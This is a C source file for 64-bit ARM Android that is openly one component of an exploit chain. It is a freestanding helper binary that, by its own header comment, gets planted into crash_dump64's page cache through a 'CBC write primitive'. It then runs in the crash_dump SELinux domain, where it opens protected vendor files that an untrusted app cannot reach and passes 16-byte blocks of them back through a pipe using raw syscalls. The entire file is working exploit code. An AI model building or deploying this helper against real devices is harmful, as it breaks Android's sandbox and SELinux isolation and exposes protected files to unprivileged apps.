/*
 * Splicehelper — minimal freestanding binary placed into crash_dump64's page
 * cache via the CBC write primitive. Runs in the crash_dump SELinux domain so
 * it can open vendor_file objects that untrusted_app cannot.
 *
 * Modes:
 *   argv[3] == "r" : read 16 bytes from file at offset and write to fd 0 (pipe)
 *   argv[3] absent : splice 16 bytes of file page into fd 1 (pipe)
 *
 * Built with -nodefaultlibs -nostartfiles -ffreestanding -static (raw syscalls).
 * SPDX-License-Identifier: GPL-2.0-only
 */
#include <fcntl.h>
#include <stdio.h>
#include <syscall.h>
#include <unistd.h>

/* Descriptor numbers prepared by the caller via dup2 before exec. */
#define READ_OUTPUT_FD 0
#define SPLICE_PIPE_FD 1

/* AES-CBC block size transferred per invocation. */
#define BLOCK_BYTES 16

/* Expected -ESPIPE return from lseek() on a pipe descriptor. */
#define ERRNO_ESPIPE_NEG (-29L)

/* Exit codes decoded by readVendorContent() in exp.c. */
#define EXIT_SUCCESS_CODE 0
#define EXIT_IO_ERROR 1
#define EXIT_SHORT_WRITE 2
#define EXIT_NOT_A_PIPE 3

static unsigned long parseDecimal(
    const char *text
);
static int stringsEqual(
    const char *first,
    const char *second
);
__attribute__((naked)) static long rawSyscall1(
    unsigned long arg0,
    unsigned long syscallNumber
);
__attribute__((naked)) static long rawSyscall3(
    unsigned long arg0,
    unsigned long arg1,
    unsigned long arg2,
    unsigned long syscallNumber
);
__attribute__((naked)) static long rawSyscall6(
    unsigned long arg0,
    unsigned long arg1,
    unsigned long arg2,
    unsigned long arg3,
    unsigned long arg4,
    unsigned long arg5,
    unsigned long syscallNumber
);

/**
 * Freestanding entry trampoline forwarding the initial stack pointer.
 */
__attribute__((naked)) void _start(void) {
    asm(".extern startFromStack\nmov x0, sp\nb startFromStack\n");
}

/**
 * Execute one read or splice operation on a vendor file using raw syscalls.
 *
 * Parameters:
 *     Mandatory:
 *         - argBlock (void *): Kernel-provided initial stack frame (argc, argv).
 */
void startFromStack(
    void *argBlock
) {
    int argumentCount = (int)*(long *)argBlock;
    char **arguments = (char **)argBlock + 1;

    if (argumentCount < 3 || argumentCount > 4) {
        rawSyscall1(EXIT_IO_ERROR, __NR_exit_group);
    }

    off64_t fileOffset = (off64_t)parseDecimal(arguments[1]);
    char *targetPath = arguments[2];
    char *mode = (char *)0;
    if (argumentCount >= 4) {
        mode = arguments[3];
    }

    int fileFd = (int)rawSyscall3(
        (unsigned long)AT_FDCWD,
        (unsigned long)targetPath,
        (unsigned long)O_RDONLY,
        __NR_openat
    );
    if (fileFd < 0) {
        rawSyscall1(EXIT_IO_ERROR, __NR_exit_group);
    }

    if (mode != (char *)0 && stringsEqual(mode, "r")) {
        rawSyscall3((unsigned long)fileFd, (unsigned long)fileOffset, SEEK_SET, __NR_lseek);
        unsigned char blockBuffer[BLOCK_BYTES];
        long bytesRead = rawSyscall3(
            (unsigned long)fileFd,
            (unsigned long)blockBuffer,
            BLOCK_BYTES,
            __NR_read
        );
        if (bytesRead != BLOCK_BYTES) {
            rawSyscall1(EXIT_IO_ERROR, __NR_exit_group);
        }
        if (rawSyscall3(READ_OUTPUT_FD, 0, SEEK_CUR, __NR_lseek) != ERRNO_ESPIPE_NEG) {
            rawSyscall1(EXIT_NOT_A_PIPE, __NR_exit_group);
        }
        long bytesWritten = rawSyscall3(
            READ_OUTPUT_FD,
            (unsigned long)blockBuffer,
            BLOCK_BYTES,
            __NR_write
        );
        unsigned long exitCode = EXIT_SHORT_WRITE;
        if (bytesWritten == BLOCK_BYTES) {
            exitCode = EXIT_SUCCESS_CODE;
        }
        rawSyscall1(exitCode, __NR_exit_group);
    }

    long spliceResult = rawSyscall6(
        (unsigned long)fileFd,
        (unsigned long)&fileOffset,
        SPLICE_PIPE_FD,
        (unsigned long)NULL,
        BLOCK_BYTES,
        SPLICE_F_MOVE,
        __NR_splice
    );
    unsigned long exitCode = EXIT_IO_ERROR;
    if (spliceResult == BLOCK_BYTES) {
        exitCode = EXIT_SUCCESS_CODE;
    }
    rawSyscall1(exitCode, __NR_exit_group);
}

/**
 * Parse an unsigned base-10 integer without libc.
 *
 * Parameters:
 *     Mandatory:
 *         - text (const char *): Null-terminated ASCII decimal string.
 * Returns:
 *     unsigned long: Parsed integer value.
 */
static unsigned long parseDecimal(
    const char *text
) {
    unsigned long value = 0;
    while (*text != '\0') {
        value = value * 10 + (unsigned long)(*text - '0');
        text++;
    }

    return value;
}

/**
 * Compare two null-terminated strings for exact equality without libc.
 *
 * Parameters:
 *     Mandatory:
 *         - first (const char *): First string.
 *         - second (const char *): Second string.
 * Returns:
 *     int: 1 when identical, 0 otherwise.
 */
static int stringsEqual(
    const char *first,
    const char *second
) {
    while (*first != '\0' && *second != '\0' && *first == *second) {
        first++;
        second++;
    }

    return *first == *second;
}

/**
 * Issue a 1-argument AArch64 Linux syscall.
 *
 * Parameters:
 *     Mandatory:
 *         - arg0 (unsigned long): First syscall argument (x0).
 *         - syscallNumber (unsigned long): Syscall number placed in x8.
 * Returns:
 *     long: Raw kernel return value.
 */
__attribute__((naked)) static long rawSyscall1(
    unsigned long arg0,
    unsigned long syscallNumber
) {
    asm volatile("mov x8, x1\nsvc 0\nret\n" ::: "x8");
}

/**
 * Issue a 3-argument AArch64 Linux syscall.
 *
 * Parameters:
 *     Mandatory:
 *         - arg0 (unsigned long): First syscall argument (x0).
 *         - arg1 (unsigned long): Second syscall argument (x1).
 *         - arg2 (unsigned long): Third syscall argument (x2).
 *         - syscallNumber (unsigned long): Syscall number placed in x8.
 * Returns:
 *     long: Raw kernel return value.
 */
__attribute__((naked)) static long rawSyscall3(
    unsigned long arg0,
    unsigned long arg1,
    unsigned long arg2,
    unsigned long syscallNumber
) {
    asm volatile("mov x8, x3\nsvc 0\nret\n" ::: "x8");
}

/**
 * Issue a 6-argument AArch64 Linux syscall.
 *
 * Parameters:
 *     Mandatory:
 *         - arg0 (unsigned long): First syscall argument (x0).
 *         - arg1 (unsigned long): Second syscall argument (x1).
 *         - arg2 (unsigned long): Third syscall argument (x2).
 *         - arg3 (unsigned long): Fourth syscall argument (x3).
 *         - arg4 (unsigned long): Fifth syscall argument (x4).
 *         - arg5 (unsigned long): Sixth syscall argument (x5).
 *         - syscallNumber (unsigned long): Syscall number placed in x8.
 * Returns:
 *     long: Raw kernel return value.
 */
__attribute__((naked)) static long rawSyscall6(
    unsigned long arg0,
    unsigned long arg1,
    unsigned long arg2,
    unsigned long arg3,
    unsigned long arg4,
    unsigned long arg5,
    unsigned long syscallNumber
) {
    asm volatile("mov x8, x6\nsvc 0\nret\n" ::: "x8");
}
